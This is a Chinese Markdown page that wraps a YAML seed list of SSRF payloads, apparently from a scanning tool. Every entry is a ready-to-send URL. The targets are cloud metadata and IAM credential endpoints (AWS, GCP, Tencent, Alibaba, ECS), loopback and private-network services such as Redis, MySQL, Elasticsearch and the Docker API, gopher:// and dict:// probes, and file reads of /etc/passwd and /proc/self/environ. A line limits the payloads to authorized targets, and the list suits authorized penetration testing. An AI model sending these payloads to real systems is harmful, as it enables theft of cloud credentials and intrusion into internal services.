# SSRF 载荷（内网与云元数据）

内网地址、协议处理器与云元数据端点载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# SSRF payload 扩充：更多内网段/协议/云元数据
seeds:
  ssrf:
    urls:
      - raw: "http://169.254.169.254/latest/meta-data/"
        ctx: ["all"]
      - raw: "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
        ctx: ["all"]
      - raw: "http://169.254.169.254/latest/user-data/"
        ctx: ["all"]
      - raw: "http://metadata.google.internal/computeMetadata/v1/"
        ctx: ["all"]
      - raw: "http://metadata.tencentyun.com/latest/meta-data/"
        ctx: ["all"]
      - raw: "http://100.100.100.200/latest/meta-data/"
        ctx: ["all"]
      - raw: "http://169.254.170.2/v2/credentials/"
        ctx: ["all"]
      - raw: "http://127.0.0.1:80/"
        ctx: ["all"]
      - raw: "http://127.0.0.1:8080/"
        ctx: ["all"]
      - raw: "http://127.0.0.1:3306/"
        ctx: ["all"]
      - raw: "http://127.0.0.1:6379/"
        ctx: ["all"]
      - raw: "http://10.0.0.1/"
        ctx: ["all"]
      - raw: "http://172.16.0.1/"
        ctx: ["all"]
      - raw: "http://192.168.1.1/"
        ctx: ["all"]
      - raw: "dict://127.0.0.1:6379/info"
        ctx: ["all"]
      - raw: "gopher://127.0.0.1:6379/_info"
        ctx: ["all"]
      - raw: "file:///etc/passwd"
        ctx: ["all"]
      - raw: "file:///proc/self/environ"
        ctx: ["all"]
      - raw: "http://127.0.0.1:2375/version"
        ctx: ["all"]
      - raw: "http://127.0.0.1:9200/"
        ctx: ["all"]
```

整理自 aimy-skill 的 `payload_seeds/ssrf.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
